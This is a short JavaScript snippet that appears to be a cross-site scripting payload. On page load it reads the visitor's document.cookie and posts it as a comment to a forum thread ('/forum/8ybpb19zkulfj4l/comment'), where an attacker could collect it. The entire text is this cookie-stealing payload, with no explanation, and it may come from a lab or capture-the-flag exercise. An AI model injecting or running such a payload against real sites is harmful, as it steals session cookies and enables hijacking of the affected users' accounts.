window.addEventListener("DOMContentLoaded", () => {
    var data = new FormData();
    var form_id = "8ybpb19zkulfj4l"

    data.append("content", document.cookie);

    fetch("/forum/" + form_id + "/comment", {
        method: "POST",
        mode: "no-cors",
        body: data
    });
});